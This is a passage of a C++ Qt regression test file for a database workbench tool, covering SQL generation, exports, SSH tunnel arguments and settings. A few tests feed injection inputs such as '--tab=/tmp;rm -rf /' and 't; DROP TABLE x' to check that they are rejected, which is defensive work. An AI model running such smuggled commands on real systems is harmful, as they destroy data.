                 QStringLiteral("INSERT INTO `shop`.`users` (`id`, `name`) VALUES ('7', 'Alice') ON DUPLICATE KEY UPDATE `name` = VALUES(`name`);"));

        const auto dupGuard = quesail::evaluateRowUpdateDuplicateSafety(
            quesail::DatabaseKind::PostgreSQL, false, QStringLiteral("(0,5)"));
        QVERIFY(dupGuard.safe);
        QCOMPARE(dupGuard.safeWhereSupplement, QStringLiteral("ctid = '(0,5)'::tid"));
    }

    // BI10 & BI11 & BI12: ERD ENUM/SQLite composite PK/FK arrow, Markdown/DateTime picker/bytea hex copy, Shortcut reassign
    {
        QCOMPARE(quesail::er::formatErColumnTypeForDiagram(
                     QStringLiteral("ENUM('pending','paid','shipped','delivered','cancelled')"), 20),
                 QStringLiteral("ENUM(5)"));

        const QStringList sqlitePks = quesail::er::extractSqliteTableLevelPrimaryKeys(
            QStringLiteral("CREATE TABLE order_items (order_id INT, line_no INT, qty INT, CONSTRAINT pk_oi PRIMARY KEY (\"order_id\" ASC, line_no DESC));"));
        QCOMPARE(sqlitePks, (QStringList{QStringLiteral("order_id"), QStringLiteral("line_no")}));

        const auto arrow = quesail::er::resolveErFkArrowStyle(false, true, false);
        QCOMPARE(arrow.sourceEndMarker, QStringLiteral("0..*"));
        QCOMPARE(arrow.targetEndMarker, QStringLiteral("0..1"));
        QVERIFY(arrow.dashed);

        QVERIFY(quesail::looksLikeMarkdownCell(QStringLiteral("## Release Notes\n- Added feature **X**")));
        const auto dt = quesail::parseDateTimeForPicker(QStringLiteral("2026-12-14T10:55:30.12+08:00"));
        QVERIFY(dt.valid);
        QCOMPARE(dt.year, 2026);
        QCOMPARE(dt.millisecond, 120);
        QCOMPARE(dt.timezoneOffset, QStringLiteral("+08:00"));

        QCOMPARE(quesail::formatByteaForSafeClipboardCopy(QByteArray::fromHex("deadbeef"), true),
                 QStringLiteral("\\xdeadbeef"));

        quesail::KeymapProfile kp = quesail::builtinKeymapProfile(quesail::KeymapPreset::Default);
        if (kp.bindings.size() >= 2) {
            const QString targetId = kp.bindings.at(0).actionId;
            const QString conflictId = kp.bindings.at(1).actionId;
            kp.bindings[1].sequence = QStringLiteral("Ctrl+Shift+K");
            const auto assignRes = quesail::assignShortcutResolvingConflict(
                kp, targetId, QStringLiteral("Ctrl+Shift+K"), true);
            QVERIFY(assignRes.updated);
            QVERIFY(assignRes.clearedConflictingActions.contains(conflictId));
        }
    }

    // BI13 & BI14 & BI15: Large catalog paging, Settings preferences, Editor line duplicate, New-row draft preserve
    {
        const auto pagePlan = quesail::computeLargeCatalogPagingPlan(32000, 2, 500, 5000);
        QCOMPARE(pagePlan.totalPages, 64);
        QCOMPARE(pagePlan.offset, 1000);
        QVERIFY(pagePlan.lazyDetailsRecommended);

        ApplicationSettings s;
        s.autoConnectOnStartup = true;
        s.showConnectionLostWarning = false;
        s.stackedMultiQueryResults = true;
        const QByteArray bundle = exportSanitizedSettingsBundle(s);
        ApplicationSettings loaded;
        QVERIFY(importSanitizedSettingsBundle(bundle, loaded));
        QCOMPARE(loaded.autoConnectOnStartup, true);
        QCOMPARE(loaded.showConnectionLostWarning, false);
        QCOMPARE(loaded.stackedMultiQueryResults, true);

        const auto dupEdit = quesail::duplicateEditorLineAtCursor(QStringLiteral("SELECT 1;\nSELECT 2;"), 3, true);
        QCOMPARE(dupEdit.newText, QStringLiteral("SELECT 1;\nSELECT 1;\nSELECT 2;"));
        QCOMPARE(dupEdit.newCursorPos, 13);

        QCOMPARE(quesail::ui::retainPendingNewRowDraftEdit(QStringLiteral("custom_val"), QStringLiteral("DEFAULT_X"), true).toString(),
                 QStringLiteral("custom_val"));
    }
}

void WorkbenchRegressionTest::testSprintBIBugFixesAndRegressions() {
    // Regression BI1 & BI2: Reject SSM shell injection; .pgpass non-match returns matched=false
    {
        bool badSsmThrew = false;
        try {
            quesail::AwsSsmPortForwardSpec bad;
            bad.instanceId = QStringLiteral("not-an-instance");
            bad.region = QStringLiteral("us-east-1");
            (void)quesail::buildAwsSsmPortForwardArgs(bad);
        } catch (const std::exception &) {
            badSsmThrew = true;
        }
        QVERIFY(badSsmThrew);

        const auto miss = quesail::matchPgPassRuleMetadata(
            QStringLiteral("db1:5432:prod:alice:pw123"), QStringLiteral("other"), 5432, QStringLiteral("prod"), QStringLiteral("alice"));
        QVERIFY(!miss.matched);
    }

    // Regression BI6 & BI7 & BI9: PG EXPLAIN ignores ANALYZE when GENERIC_PLAN active; bad/truncated CBOR rejected; no-key table warns
    {
        const QString pgGeneric = quesail::buildDialectExplainSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("SELECT * FROM t WHERE id = $1"), true, true, 16);
        QVERIFY(!pgGeneric.contains(QStringLiteral("ANALYZE")));

        QVERIFY(!quesail::decodeCborToJsonPreview(QByteArray::fromHex("9f")).valid);
        QVERIFY(!quesail::decodeCborToJsonPreview(QByteArray::fromHex("6561")).valid);

        const auto noKeyGuard = quesail::evaluateRowUpdateDuplicateSafety(
            quesail::DatabaseKind::MySQL, false, {});
        QVERIFY(!noKeyGuard.safe);
        QVERIFY(noKeyGuard.requiresUniqueKeyWarning);
        QCOMPARE(noKeyGuard.safeWhereSupplement, QStringLiteral("LIMIT 1"));
    }

    // Regression BI11 & BI13: Reject invalid calendar dates like Feb 30; empty catalog has 0 pages
    {
        QVERIFY(!quesail::parseDateTimeForPicker(QStringLiteral("2026-02-30 12:00:00")).valid);
        const auto emptyCatalog = quesail::computeLargeCatalogPagingPlan(0, 5, 500, 5000);
        QCOMPARE(emptyCatalog.totalPages, 0);
        QCOMPARE(emptyCatalog.offset, 0);
        QVERIFY(!emptyCatalog.lazyDetailsRecommended);
    }
}

void WorkbenchRegressionTest::testSprintBJFeatures() {
    // BJ1 & BJ2: Redshift fallback catalog SQL, BigQuery table metadata, nested struct preview, Drive OAuth scope
    {
        const QString rsFallback = quesail::buildRedshiftTablesFallbackSql(QStringLiteral("analytics"), false);
        QVERIFY(rsFallback.contains(QStringLiteral("pg_catalog.pg_class")));
        QVERIFY(!rsFallback.contains(QStringLiteral("svv_table_info")));

        const QString bqSql = quesail::buildBigQueryTableDetailsSql(QStringLiteral("my-proj"), QStringLiteral("sales"), QStringLiteral("orders"));
        QVERIFY(bqSql.contains(QStringLiteral("INFORMATION_SCHEMA.TABLE_STORAGE")));

        const QJsonObject nestedObj{
            {QStringLiteral("user"), QJsonObject{{QStringLiteral("id"), 9}, {QStringLiteral("tags"), QJsonArray{QStringLiteral("vip")}}}}
        };
        const QString nestedPreview = quesail::formatBigQueryNestedValuePreview(nestedObj, 4, 256);
        QVERIFY(nestedPreview.contains(QStringLiteral("\"tags\":[\"vip\"]")));

        const QStringList bqScopes = quesail::bigQueryRequiredOAuthScopes(true);
        QVERIFY(bqScopes.contains(QStringLiteral("https://www.googleapis.com/auth/drive.readonly")));
    }

    // BJ3 & BJ4 & BJ14: SQL Server routine DDL, EXEC params, GaussDB slashes, multi-schema MSSQL, Azure DBs, view cols, Oracle RPC strip
    {
        QVERIFY(quesail::buildSqlServerRoutineSourceSql(QStringLiteral("sales"), QStringLiteral("usp_Refresh"))
                    .contains(QStringLiteral("OBJECT_DEFINITION(OBJECT_ID(N'[sales].[usp_Refresh]'))")));

        const QString execSql = quesail::buildSqlServerExecProcedureSql(
            QStringLiteral("dbo"), QStringLiteral("usp_FindUser"),
            {{QStringLiteral("UserId"), 42}, {QStringLiteral("@Email"), QStringLiteral("a@b.com")}});
        QCOMPARE(execSql, QStringLiteral("EXEC [dbo].[usp_FindUser] @UserId = 42, @Email = N'a@b.com';"));

        QCOMPARE(quesail::normalizeGaussDbRoutineSlashes(QStringLiteral("BEGIN NULL; END;\n//\n")),
                 QStringLiteral("BEGIN NULL; END;\n/\n"));

        QCOMPARE(quesail::formatSqlServerIdentityClause(100, 5), QStringLiteral("IDENTITY(100, 5)"));
        QVERIFY(quesail::buildSqlServerAllSchemasMetadataSql(QStringLiteral("tenant")).contains(QStringLiteral("JOIN sys.schemas")));
        QVERIFY(quesail::buildSqlServerBackupDatabaseSql(QStringLiteral("erp"), QStringLiteral("/var/opt/mssql/erp.bak"), false, true, true)
                    .contains(QStringLiteral("WITH COPY_ONLY, COMPRESSION, STATS = 5;")));
        QVERIFY(quesail::buildAzureSqlDatabasesCatalogSql(false).contains(QStringLiteral("AND state = 0")));
        QVERIFY(quesail::buildViewColumnsCatalogSql(quesail::DatabaseKind::Snowflake, QStringLiteral("αβ"), QStringLiteral("V_TEST"))
                    .contains(QStringLiteral("TABLE_SCHEMA = 'αβ'")));
        QCOMPARE(quesail::stripTrailingSemicolonsForOracleRpc(QStringLiteral("SELECT * FROM dual; ")),
                 QStringLiteral("SELECT * FROM dual"));
        QCOMPARE(quesail::stripTrailingSemicolonsForOracleRpc(QStringLiteral("BEGIN NULL; END;")),
                 QStringLiteral("BEGIN NULL; END;"));
    }

    // BJ5 & BJ6 & BJ7 & BJ8: DB2 short names & DECIMAL clamp, Auto IDs (ULID/CUID2/NanoID), FK related filter, rNacos endpoint
    {
        QVERIFY(quesail::buildDb2SystemShortNamesCatalogSql(QStringLiteral("MYLIB"), QStringLiteral("ORDERS"))
                    .contains(QStringLiteral("QSYS2.SYSCOLUMNS")));
        QCOMPARE(quesail::normalizeDb2DecimalColumnType(40, 12), QStringLiteral("DECIMAL(31, 12)"));

        const QString ulid = quesail::generateAutoRecordId(quesail::AutoIdKind::Ulid);
        QCOMPARE(ulid.size(), 26);
        const QString cuid = quesail::generateAutoRecordId(quesail::AutoIdKind::Cuid2, 16);
        QCOMPARE(cuid.size(), 16);
        QVERIFY(cuid.at(0).isLetter() && cuid.at(0).isLower());
        const QString nano = quesail::generateAutoRecordId(quesail::AutoIdKind::NanoId, 12);
        QCOMPARE(nano.size(), 12);

        const QString fkFilter = quesail::buildFkRelatedFieldFilterSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("o"), QStringLiteral("customer_id"),
            QStringLiteral("public"), QStringLiteral("customers"), QStringLiteral("id"),
            QStringLiteral("name"), QStringLiteral("Acme"), true);
        QVERIFY(fkFilter.contains(QStringLiteral("EXISTS (SELECT 1 FROM \"public\".\"customers\" _fk")));
        QVERIFY(fkFilter.contains(QStringLiteral("_fk.\"name\" LIKE '%Acme%'")));

        const auto rNacos = quesail::normalizeNacosApiPaths(QStringLiteral("/"), true);
        QVERIFY(rNacos.isRnacosCompatible);
        QCOMPARE(rNacos.configApiPath, QStringLiteral("/v1/cs/configs"));
        QCOMPARE(rNacos.authApiPath, QStringLiteral("/v1/auth/login"));
    }

    // BJ9 & BJ10 & BJ11: Script progress, routine script bypass, generated column RO, SQLite STRICT, PG constraints, quick SELECT
    {
        const auto prog = quesail::computeSqlScriptProgress(3, 10, 45, QStringLiteral("UPDATE   users   SET active = 1;"));
        QCOMPARE(prog.percent, 30.0);
        QCOMPARE(prog.currentPreview, QStringLiteral("UPDATE users SET active = 1;"));

        QVERIFY(quesail::shouldBypassStandardSplitForRoutineScript(
            quesail::DatabaseKind::SQLServer, QStringLiteral("CREATE PROCEDURE dbo.p1 AS BEGIN SELECT 1; SELECT 2; END;")));
        QVERIFY(!quesail::shouldBypassStandardSplitForRoutineScript(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("SELECT 1; SELECT 2;")));

        quesail::TableColumn genCol;
        genCol.name = QStringLiteral("full_name");
        genCol.generatedExpression = QStringLiteral("first_name || ' ' || last_name");
        QVERIFY(quesail::isColumnGeneratedReadOnly(genCol));

        QCOMPARE(quesail::appendSqliteStrictTableOption(QStringLiteral("CREATE TABLE kv (k TEXT PRIMARY KEY, v ANY);"), true, true),
                 QStringLiteral("CREATE TABLE kv (k TEXT PRIMARY KEY, v ANY) WITHOUT ROWID, STRICT;"));
        QVERIFY(quesail::buildPostgresConstraintsPropertiesSql(QStringLiteral("public"), QStringLiteral("orders"))
                    .contains(QStringLiteral("pg_catalog.pg_constraint")));

        QCOMPARE(quesail::buildQuickTableSelectSql(
                     quesail::DatabaseKind::MySQL, QStringLiteral("app"), QStringLiteral("events"), {}, 100, true),
                 QStringLiteral("select * from `app`.`events` limit 100;"));
    }

    // BJ12 & BJ13 & BJ15: Auto-fit column pixel width, structure search, settings prefs, SQL Server auth hints
    {
        const int colPx = quesail::ui::computeAutoFitColumnPixelWidth(
            QStringLiteral("description"),
            QStringList{QStringLiteral("short"), QStringLiteral("longer descriptive cell value")}, 8, 64, 640);
        QVERIFY(colPx >= 29 * 8 + 32);

        const auto idxList = quesail::ui::filterStructureRowsByQuery(
            {QStringLiteral("id"), QStringLiteral("created_at"), QStringLiteral("tenant_key")},
            {QStringLiteral("bigint"), QStringLiteral("timestamp"), QStringLiteral("varchar")},
            {QString{}, QStringLiteral("审计时间"), QStringLiteral("租户")},
            QStringLiteral("审计"));
        QCOMPARE(idxList, QVector<int>{1});

        ApplicationSettings s;
        s.disableFkDictionaryOnEdit = true;
        s.useMonospaceGridFont = true;
        s.prominentConnectionColorBanner = false;
        s.lowercaseGeneratedSqlKeywords = true;
        const QByteArray bundle = exportSanitizedSettingsBundle(s);
        ApplicationSettings loaded;
        QVERIFY(importSanitizedSettingsBundle(bundle, loaded));
        QCOMPARE(loaded.disableFkDictionaryOnEdit, true);
        QCOMPARE(loaded.useMonospaceGridFont, true);
        QCOMPARE(loaded.prominentConnectionColorBanner, false);
        QCOMPARE(loaded.lowercaseGeneratedSqlKeywords, true);

        const auto winAuth = quesail::evaluateSqlServerAuthOptions(true, false, QStringLiteral("SQLEXPRESS"), 10);
        QVERIFY(!winAuth.requiresUserPassword);
        QVERIFY(!winAuth.requiresExplicitPort);
        QCOMPARE(winAuth.hints.size(), 2);

        const auto mfaAuth = quesail::evaluateSqlServerAuthOptions(false, true, {}, 16);
        QVERIFY(mfaAuth.reuseMfaBrowserTokenCache);
    }
}

void WorkbenchRegressionTest::testSprintBJBugFixesAndRegressions() {
    // Regression BJ4 & BJ5 & BJ6: Zero IDENTITY increment rejected; DB2 decimal scale clamped <= precision; generated normal col is writable
    {
        bool badIdentThrew = false;
        try {
            (void)quesail::formatSqlServerIdentityClause(1, 0);
        } catch (const std::exception &) {
            badIdentThrew = true;
        }
        QVERIFY(badIdentThrew);

        QCOMPARE(quesail::normalizeDb2DecimalColumnType(5, 10), QStringLiteral("DECIMAL(5, 5)"));
        quesail::TableColumn normalCol;
        normalCol.name = QStringLiteral("email");
        QVERIFY(!quesail::isColumnGeneratedReadOnly(normalCol));
    }

    // Regression BJ2 & BJ10 & BJ11: BigQuery rejects invalid project id; SQLite STRICT avoids double keyword; SQLServer quick SELECT uses TOP
    {
        QVERIFY(quesail::buildBigQueryTableDetailsSql(QStringLiteral("BAD_PROJECT"), QStringLiteral("ds"), QStringLiteral("tbl")).isEmpty());
        QCOMPARE(quesail::appendSqliteStrictTableOption(QStringLiteral("CREATE TABLE x (id INT) STRICT;"), true, false),
                 QStringLiteral("CREATE TABLE x (id INT) STRICT;"));
        QCOMPARE(quesail::buildQuickTableSelectSql(quesail::DatabaseKind::SQLServer, QStringLiteral("dbo"), QStringLiteral("logs"), {}, 50, false),
                 QStringLiteral("SELECT TOP (50) * FROM [dbo].[logs];"));
    }
}

void WorkbenchRegressionTest::testSprintBKFeatures() {
    // BK1 & BK2 & BK3: Export aliases/timestamps/decimal locale, XLSX chunking/OpenOffice A1 refs, pg_dump table filter & per-table files
    {
        QCOMPARE(quesail::resolveExportColumnHeaders({QStringLiteral("c1"), QStringLiteral("c2")},
                                                     {QStringLiteral("order_total"), QString{}}),
                 (QStringList{QStringLiteral("order_total"), QStringLiteral("c2")}));
        QCOMPARE(quesail::formatCsvTimestampForExcel(QStringLiteral("2026-12-14 11:10:05.123456"), true),
                 QStringLiteral("2026-12-14 11:10:05"));
        QCOMPARE(quesail::formatLocalizedCsvDecimal(QStringLiteral("-1234.56"), QLatin1Char(',')),
                 QStringLiteral("-1234,56"));

        const auto chunk = quesail::planXlsxRowChunking(120001, 50000);
        QCOMPARE(chunk.sheetCount, 3);
        QVERIFY(chunk.splitRequired);
        QCOMPARE(quesail::formatOpenOfficeCompatibleXlsxCellRef(0, 0), QStringLiteral("A1"));
        QCOMPARE(quesail::formatOpenOfficeCompatibleXlsxCellRef(9, 27), QStringLiteral("AB10"));

        QCOMPARE(quesail::buildPgDumpSelectedTableArgs({QStringLiteral("public.orders")}, {QStringLiteral("public.audit_tmp")}),
                 (QStringList{QStringLiteral("--table=public.orders"), QStringLiteral("--exclude-table=public.audit_tmp")}));
        const auto sepFiles = quesail::planSeparateTableDumpFiles(
            QStringLiteral("/tmp/dumps"), {QStringLiteral("users"), QStringLiteral("orders")}, QStringLiteral("sql"));
        QCOMPARE(sepFiles.size(), 2);
        QVERIFY(sepFiles.at(1).filePath.endsWith(QStringLiteral("/orders.sql")));
    }

    // BK4 & BK5 & BK6: In-place tab context update, unsaved close confirm, single-table SELECT edit target, integer coercion, tree state & Firebird/IRIS
    {
        QVector<quesail::ui::TabConnectionContext> tabs{
            {1, QStringLiteral("p1"), QStringLiteral("db1"), quesail::ConnectionEnvironment::Development, QColor{}},
            {2, QStringLiteral("p1"), QStringLiteral("db2"), quesail::ConnectionEnvironment::Production, QColor{}}
        };
        QVERIFY(quesail::ui::updateTabConnectionContextInPlace(
            tabs, 2, QStringLiteral("p2"), QStringLiteral("prod_new"), quesail::ConnectionEnvironment::Production, false));
        QCOMPARE(tabs.at(0).databaseName, QStringLiteral("db1"));
        QCOMPARE(tabs.at(1).databaseName, QStringLiteral("prod_new"));
        QVERIFY(quesail::ui::shouldConfirmBeforeClosingQueryTab(true, QStringLiteral("SELECT 1;"), true));

        const auto selTarget = quesail::detectEditableSingleTableFromSelect(
            QStringLiteral("SELECT id, name FROM \"public\".\"customers\" WHERE active = true;"));
        QVERIFY(selTarget.editable);
        QCOMPARE(selTarget.schema, QStringLiteral("public"));
        QCOMPARE(selTarget.table, QStringLiteral("customers"));

        const auto iv = quesail::coerceIntegerCellSafely(QVariant(QStringLiteral("  4096 ")));
        QVERIFY(iv.has_value());
        QCOMPARE(*iv, qint64(4096));

        const QSet<QString> kept = quesail::intersectExpandedTreeKeysOnRefresh(
            {QStringLiteral("db1/public"), QStringLiteral("db1/dropped")},
            {QStringLiteral("db1/public"), QStringLiteral("db1/new_s")});
        QCOMPARE(kept, QSet<QString>{QStringLiteral("db1/public")});

        QCOMPARE(quesail::fuzzyRankTableFilterMatches({QStringLiteral("z_ord"), QStringLiteral("ord"), QStringLiteral("app_orders")}, QStringLiteral("ord")).first(),
                 QStringLiteral("ord"));
        QCOMPARE(quesail::preserveExactQuotedObjectName(QStringLiteral("\" leading_space\""), true),
                 QStringLiteral(" leading_space"));
        QVERIFY(quesail::isIrisSystemSchemaOrTable(QStringLiteral("%Library")));
        QVERIFY(quesail::isIrisSystemSchemaOrTable(QStringLiteral("Ens_Config")));
    }

    // BK7, BK8, BK9, BK10, BK11: PG ENUM values/ADD VALUE, template vars (no password!), IANA tz, ORA-17820, zoom clamp, fetch budget, shortcut norm
    {
        QVERIFY(quesail::buildPostgresEnumValuesCatalogSql(QStringLiteral("public"), QStringLiteral("order_status"))
                    .contains(QStringLiteral("pg_catalog.pg_enum")));
        QCOMPARE(quesail::buildPostgresAddEnumValueSql(QStringLiteral("public"), QStringLiteral("order_status"),
                                                       QStringLiteral("refunded"), QStringLiteral("paid"), true),
                 QStringLiteral("ALTER TYPE \"public\".\"order_status\" ADD VALUE IF NOT EXISTS 'refunded' AFTER 'paid';"));

        QCOMPARE(quesail::expandConnectionTemplateVariables(
                     QStringLiteral("jdbc:postgresql://${host}:${port}/${database}?currentSchema=${schema}&user=${user}&pw=${password}"),
                     QStringLiteral("pg.internal"), 5432, QStringLiteral("core"), QStringLiteral("app"), QStringLiteral("alice")),
                 QStringLiteral("jdbc:postgresql://pg.internal:5432/core?currentSchema=app&user=alice&pw=${password}"));

        QVERIFY(quesail::isValidIanaTimezoneSetting(QStringLiteral("Asia/Shanghai")));
        QVERIFY(!quesail::isValidIanaTimezoneSetting(QStringLiteral("Mars/Olympus/Mons/Extra")));
        QVERIFY(quesail::diagnoseOracleConnectionDescriptorError(QStringLiteral("ORA-17820: Invalid service name"))
                    .contains(QStringLiteral("Service Name")));

        const auto zoom = quesail::clampDashboardChartZoom(128.0, 300, 0.25, 16.0);
        QVERIFY(zoom.clamped);
        QCOMPARE(zoom.zoomFactor, 16.0);
        QCOMPARE(zoom.visibleWindowSeconds, 19);

        const auto budget = quesail::computeSafeFetchBatchBudget(1024 * 1024, 16 * 1024 * 1024, 1000);
        QVERIFY(budget.reducedForWideRow);
        QCOMPARE(budget.recommendedRowsPerFetch, 16);

        QCOMPARE(quesail::normalizeShortcutSequenceInput(QStringLiteral("ctrl + tab")), QStringLiteral("Ctrl+Tab"));
    }

    // BK12, BK13, BK14, BK15: Preferences, batched multi-row INSERT, query history dedup, data compare equal
    {
        ApplicationSettings s;
        s.autofocusEditorOnNewTab = false;
        s.colorCodeTabsByConnection = true;
        s.confirmCloseUnsavedQueryTab = false;
        s.alwaysPrettyPrintJsonCells = true;
        s.displayTimezone = QStringLiteral("America/New_York");
        const QByteArray bundle = exportSanitizedSettingsBundle(s);
        ApplicationSettings loaded;
        QVERIFY(importSanitizedSettingsBundle(bundle, loaded));
        QCOMPARE(loaded.autofocusEditorOnNewTab, false);
        QCOMPARE(loaded.alwaysPrettyPrintJsonCells, true);
        QCOMPARE(loaded.displayTimezone, QStringLiteral("America/New_York"));

        const QStringList batchSql = quesail::buildBatchedMultiRowInsertSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("public"), QStringLiteral("items"),
            QStringList{QStringLiteral("id"), QStringLiteral("name")},
            {{QStringLiteral("1"), QStringLiteral("a")}, {QStringLiteral("2"), QStringLiteral("b")}}, 500);
        QCOMPARE(batchSql.size(), 1);
        QVERIFY(batchSql.at(0).contains(QStringLiteral("('1', 'a'),\n('2', 'b');")));

        QVector<quesail::QueryHistoryEntry> entries(3);
        entries[0].executedAtUtcMs = 100;
        entries[0].profileId = QStringLiteral("p1");
        entries[0].database = QStringLiteral("d1");
        entries[0].sql = QStringLiteral("SELECT   * FROM t;");
        entries[1].executedAtUtcMs = 200;
        entries[1].profileId = QStringLiteral("p1");
        entries[1].database = QStringLiteral("d1");
        entries[1].sql = QStringLiteral("SELECT * FROM t;");
        entries[2].executedAtUtcMs = 150;
        entries[2].profileId = QStringLiteral("p1");
        entries[2].database = QStringLiteral("d1");
        entries[2].sql = QStringLiteral("SELECT 2;");
        const auto deduped = quesail::deduplicateRecentHistoryEntries(entries, 10);
        QCOMPARE(deduped.size(), 2);
        QCOMPARE(deduped.at(0).executedAtUtcMs, qint64(200));

        quesail::DataCompareOptions cmpOpts;
        cmpOpts.trimStrings = true;
        cmpOpts.caseInsensitiveStrings = true;
        cmpOpts.nullEqualsEmpty = true;
        QVERIFY(quesail::dataCompareValuesEqual(QStringLiteral("  Hello "), QStringLiteral("hello"), cmpOpts));
        QVERIFY(quesail::dataCompareValuesEqual(QVariant(), QStringLiteral(" "), cmpOpts));
    }
}

void WorkbenchRegressionTest::testSprintBKBugFixesAndRegressions() {
    // Regression BK1 & BK2 & BK5: Non-decimal IP strings untouched; Excel bounds enforced; JOIN SELECT rejected for editing
    {
        QCOMPARE(quesail::formatLocalizedCsvDecimal(QStringLiteral("192.168.1.1"), QLatin1Char(',')),
                 QStringLiteral("192.168.1.1"));
        QVERIFY(quesail::formatOpenOfficeCompatibleXlsxCellRef(2000000, 0).isEmpty());
        QVERIFY(!quesail::detectEditableSingleTableFromSelect(
                     QStringLiteral("SELECT u.id FROM users u JOIN orders o ON o.uid = u.id;")).editable);
        QVERIFY(!quesail::coerceIntegerCellSafely(QStringLiteral("abc")).has_value());
    }

    // Regression BK3 & BK9 & BK15: pg_dump rejects semicolon; NaN chart zoom resets to 1.0; strict DataCompare rejects NULL==empty
    {
        bool badTableThrew = false;
        try {
            (void)quesail::buildPgDumpSelectedTableArgs({QStringLiteral("t; DROP TABLE x")});
        } catch (const std::exception &) {
            badTableThrew = true;
        }
        QVERIFY(badTableThrew);

        const auto nanZoom = quesail::clampDashboardChartZoom(std::numeric_limits<double>::quiet_NaN(), 300);
        QVERIFY(nanZoom.clamped);
        QCOMPARE(nanZoom.zoomFactor, 1.0);

        quesail::DataCompareOptions strictOpts;
        strictOpts.nullEqualsEmpty = false;
        QVERIFY(!quesail::dataCompareValuesEqual(QVariant(), QStringLiteral(""), strictOpts));
    }
}

void WorkbenchRegressionTest::testSprintBLFeatures() {
    // BL1 & BL2 & BL3: Binary PK predicate, PK value update, PG composite literal, DEFINER strip, safe mysqldump flags, CSV line endings & column defaults
    {
        const QByteArray pkBytes = QByteArray::fromHex("0102aabb");
        QCOMPARE(quesail::formatBinaryPrimaryKeyPredicate(quesail::DatabaseKind::MariaDB, QStringLiteral("uid"), pkBytes),
                 QStringLiteral("`uid` = UNHEX('0102AABB')"));
        QCOMPARE(quesail::formatBinaryPrimaryKeyPredicate(quesail::DatabaseKind::PostgreSQL, QStringLiteral("uid"), pkBytes),
                 QStringLiteral("\"uid\" = '\\x0102aabb'::bytea"));

        QCOMPARE(quesail::buildPrimaryKeyChangeUpdateSql(
                     quesail::DatabaseKind::MySQL, QStringLiteral("`app`.`users`"),
                     QStringLiteral("id"), QVariant(10), QVariant(20), QStringLiteral("INT")),
                 QStringLiteral("UPDATE `app`.`users` SET `id` = 20 WHERE `id` = 10;"));

        QCOMPARE(quesail::formatPostgresCompositeTypeLiteral({QStringLiteral("10 Main"), QStringLiteral("Austin")}, QStringLiteral("public.addr_t")),
                 QStringLiteral("'(\"10 Main\",\"Austin\")'::\"public\".\"addr_t\""));

        const QString stripped = quesail::stripMysqlDefinerClauses(
            QStringLiteral("CREATE /*!50013 DEFINER=`admin`@`%` SQL SECURITY DEFINER */ VIEW v1 AS SELECT 'DEFINER=`keep`' AS txt;"));
        QVERIFY(!stripped.contains(QStringLiteral("DEFINER=`admin`")));
        QVERIFY(stripped.contains(QStringLiteral("'DEFINER=`keep`'")));

        QStringList rejected;
        const QStringList safeFlags = quesail::filterSafeMysqlDumpExtraFlags(
            {QStringLiteral("--single-transaction"), QStringLiteral("--routines"), QStringLiteral("--tab=/tmp;rm -rf /")}, &rejected);
        QCOMPARE(safeFlags, (QStringList{QStringLiteral("--single-transaction"), QStringLiteral("--routines")}));
        QCOMPARE(rejected.size(), 1);

        QCOMPARE(quesail::sanitizeCsvRecordTrailingLineEndings({QStringLiteral("a"), QStringLiteral("b\r\n")}),
                 (QStringList{QStringLiteral("a"), QStringLiteral("b")}));

        const auto mapped = quesail::projectImportRowsWithDefaults(
            {QStringList{QStringLiteral("101")}},
            {{QStringLiteral("id"), 0, QString{}}, {QStringLiteral("status"), -1, QStringLiteral("pending")}});
        QCOMPARE(mapped.at(0), (QStringList{QStringLiteral("101"), QStringLiteral("pending")}));
    }

    // BL4 & BL5 & BL6: Native SSH CLI args (socket/Kerberos/Tailscale), PEM DER decode & sslmode, AI proxy without secret leak
    {
        quesail::SshCliTunnelSpec ssh;
        ssh.sshUser = QStringLiteral("ops");
        ssh.sshHost = QStringLiteral("bastion.tailnet.ts.net");
        ssh.localPort = 15432;
        ssh.remoteUnixSocketPath = QStringLiteral("/var/run/postgresql/.s.PGSQL.5432");
        ssh.enableGssapiKerberos = true;
        QVERIFY(quesail::isTailscaleSshHost(ssh.sshHost));
        QVERIFY(quesail::isTailscaleSshHost(QStringLiteral("100.80.12.5")));
        const QStringList sshArgs = quesail::buildNativeSshCliTunnelArgs(ssh);
        QVERIFY(sshArgs.contains(QStringLiteral("GSSAPIAuthentication=yes")));
        QVERIFY(sshArgs.contains(QStringLiteral("127.0.0.1:15432:/var/run/postgresql/.s.PGSQL.5432")));

        QString pemErr;
        const QString validPem = QStringLiteral(
            "-----BEGIN CERTIFICATE-----\nAQIDBA==\n-----END CERTIFICATE-----\n");
        const QByteArray der = quesail::extractPemCertificateDerBytes(validPem, &pemErr);
        QCOMPARE(der, QByteArray::fromHex("01020304"));
        QCOMPARE(quesail::normalizePostgresSslMode(QStringLiteral("verify-full")), QStringLiteral("verify-full"));

        const auto proxy = quesail::validateAiAssistantProxyUrl(QStringLiteral("socks5://alice:s3cret@proxy.internal:1080"));
        QVERIFY(proxy.valid);
        QVERIFY(proxy.hasAuth);
        QCOMPARE(proxy.sanitizedDisplayUrl, QStringLiteral("socks5://proxy.internal:1080"));
        QVERIFY(!proxy.sanitizedDisplayUrl.contains(QStringLiteral("s3cret")));
    }

    // BL7, BL8, BL9, BL10: Invisible column, MariaDB BASE TABLE, SQL Server version-safe is_external, PG lock timeout, LIKE escape & ProxySQL
    {
        QVERIFY(quesail::isColumnMarkedInvisible(QStringLiteral("STORED GENERATED INVISIBLE")));
        QVERIFY(quesail::buildMariaDbTablesExcludingSequencesSql(QStringLiteral("app")).contains(QStringLiteral("TABLE_TYPE = 'BASE TABLE'")));
        QVERIFY(quesail::buildSqlServerTablesVersionSafeSql(QStringLiteral("dbo"), 11).contains(QStringLiteral("CAST(0 AS BIT) AS is_external")));
        QVERIFY(quesail::buildSqlServerTablesVersionSafeSql(QStringLiteral("dbo"), 15).contains(QStringLiteral("t.is_external")));
        QCOMPARE(quesail::buildPostgresMetadataLockSafePrefix(1500, 4000),
                 QStringLiteral("SET LOCAL lock_timeout = '1500ms';\nSET LOCAL statement_timeout = '4000ms';"));

        QCOMPARE(quesail::escapeLikePatternForDialect(quesail::DatabaseKind::SQLServer, QStringLiteral("[foo]_100%")),
                 QStringLiteral("[[]foo[]][_]100[%]"));
        QVERIFY(quesail::isProxySqlAdminEndpoint(quesail::DatabaseKind::MySQL, 6032));
